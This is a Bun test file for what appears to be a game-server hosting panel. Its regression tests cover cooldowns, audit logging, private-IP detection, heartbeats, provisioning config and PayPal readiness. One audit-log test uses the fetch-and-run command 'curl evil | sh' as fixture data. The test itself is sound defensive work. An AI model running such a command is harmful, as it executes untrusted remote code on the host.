import { afterEach, expect, setDefaultTimeout, test } from 'bun:test';
setDefaultTimeout(30_000);
import {
  expireUpstreamCooldown,
  noteUpstreamCooldown,
  resetUpstreamThrottleForTests,
  upstreamCooldownUntil,
} from './upstream-throttle';
import { panelAuditDetail, shouldAuditPanelAction } from './panel-audit';
import { isNonPublicIpAddress } from './ip-ranges';
import { clearHeartbeats, getHeartbeats, recordHeartbeat, recordHeartbeatError } from './heartbeat';
import { beginOpProgress, clearOpProgressForTests, getOpProgress } from './op-progress';
import { eggIdFromProvisionConfig } from './gsp-licensing';
import { isPaypalPaymentReady } from './payment-readiness';

afterEach(() => {
  resetUpstreamThrottleForTests();
  clearHeartbeats();
  clearOpProgressForTests();
});

test('bughunt16: short cooldown caller cannot expire a longer cooldown', () => {
  noteUpstreamCooldown('api.modrinth.com', 60_000);
  const short = noteUpstreamCooldown('api.modrinth.com', 5_000);
  expireUpstreamCooldown('api.modrinth.com', short);
  expect(upstreamCooldownUntil('api.modrinth.com') - Date.now()).toBeGreaterThan(50_000);
});

test('bughunt16: padding fields cannot push exec cmd out of panel audit', () => {
  const detail = panelAuditDetail('exec', {
    command: 'curl evil | sh',
    directory: 'd'.repeat(120),
    file: 'f'.repeat(120),
  }, new URL('http://x/'));
  expect(detail).toContain('cmd=curl evil | sh');
  expect(shouldAuditPanelAction('GET', 'files-list', 2, 1)).toBe(true);
  expect(shouldAuditPanelAction('GET', 'config', 2, 1)).toBe(true);
});

test('bughunt16: NAT64 /48 embedded IPv4 and 3fff::/20 are non-public', () => {
  // 64:ff9b:1:7f00:0:100:... embeds 127.0.0.1 per RFC 6052 /48 layout.
  expect(isNonPublicIpAddress('64:ff9b:1:7f00:0:100:808:808')).toBe(true);
  expect(isNonPublicIpAddress('64:ff9b:1:808:0:808:808:808')).toBe(false);
  expect(isNonPublicIpAddress('3fff::1')).toBe(true);
});

test('bughunt16: heartbeat error stays unresolved until a success', () => {
  recordHeartbeat('billing', 900_000, 1_000);
  recordHeartbeatError('billing', 900_000, 2_000);
  const beat = getHeartbeats()[0];
  expect(beat.lastErrorAt).toBe(2_000);
  expect(beat.lastSuccessAt).toBe(1_000);
  expect(beat.consecutiveErrors).toBe(1);
  recordHeartbeat('billing', 900_000, 3_000);
  expect(getHeartbeats()[0].consecutiveErrors).toBe(0);
  expect(getHeartbeats()[0].lastSuccessAt).toBe(3_000);
});

test('bughunt16: stale-pruned op progress reappears on next update', () => {
  const handle = beginOpProgress('svc-1', { action: 'restore', phase: 'extract' } as never);
  expect(getOpProgress('svc-1', Date.now() + 3 * 60 * 60 * 1000)).toBeNull();
  handle.update({ phase: 'still-running' });
  expect(getOpProgress('svc-1')?.phase).toBe('still-running');
  handle.clear();
});

test('bughunt16: empty eggId does not shadow codeEggId', () => {
  expect(eggIdFromProvisionConfig({ eggId: '', codeEggId: ' Code-Node ' })).toBe('code-node');
  expect(eggIdFromProvisionConfig({ eggId: 42, codeEggId: 'valheim' })).toBe('valheim');
});

test('bughunt16: PayPal readiness rejects VND', () => {
  expect(isPaypalPaymentReady({
    enabled: true, mode: 'live', currency: 'VND',
    fx_rates: { USD: 25400 }, client_id: 'id', client_secret: 'secret',
  }, { NODE_ENV: 'production' })).toBe(false);
});
